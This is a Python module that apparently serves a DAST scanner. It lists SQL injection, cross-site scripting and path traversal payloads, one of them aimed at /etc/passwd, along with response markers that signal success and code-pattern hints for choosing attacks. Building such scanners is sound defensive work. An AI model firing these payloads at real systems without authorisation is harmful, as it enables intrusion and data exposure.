"""Attack payload library + response oracles used by the DAST generator."""

SQLI = ["' OR 1=1 --", "%' OR 1=1 --", "'", "\" OR \"\"=\"", "1' UNION SELECT 1,2,3 --"]
XSS = ["<script>alert(1337)</script>", "\"><img src=x onerror=alert(1337)>", "<svg/onload=alert(1337)>"]
TRAVERSAL = ["../main.py", "../../app/main.py", "../../../../../../etc/passwd", "..\\main.py"]

SQL_ERROR_MARKERS = ["sqlite3", "syntax error", "unrecognized token", "OperationalError", "Traceback",
                     "unterminated", "SQL"]
TRAVERSAL_MARKERS = ["import ", "root:x:", "def ", "[boot loader]"]

# what code patterns suggest which attack categories
CATEGORY_HINTS = {
    "sqli": ["execute(", "SELECT", "INSERT", "UPDATE", "DELETE", "cursor"],
    "xss": ["<html", "<h1", "<div", "render_template_string", "Markup(", "f\"<", "f'<"],
    "path_traversal": ["send_file", "open(", "os.path.join", "send_from_directory"],
}

PAYLOADS = {"sqli": SQLI, "xss": XSS, "path_traversal": TRAVERSAL}
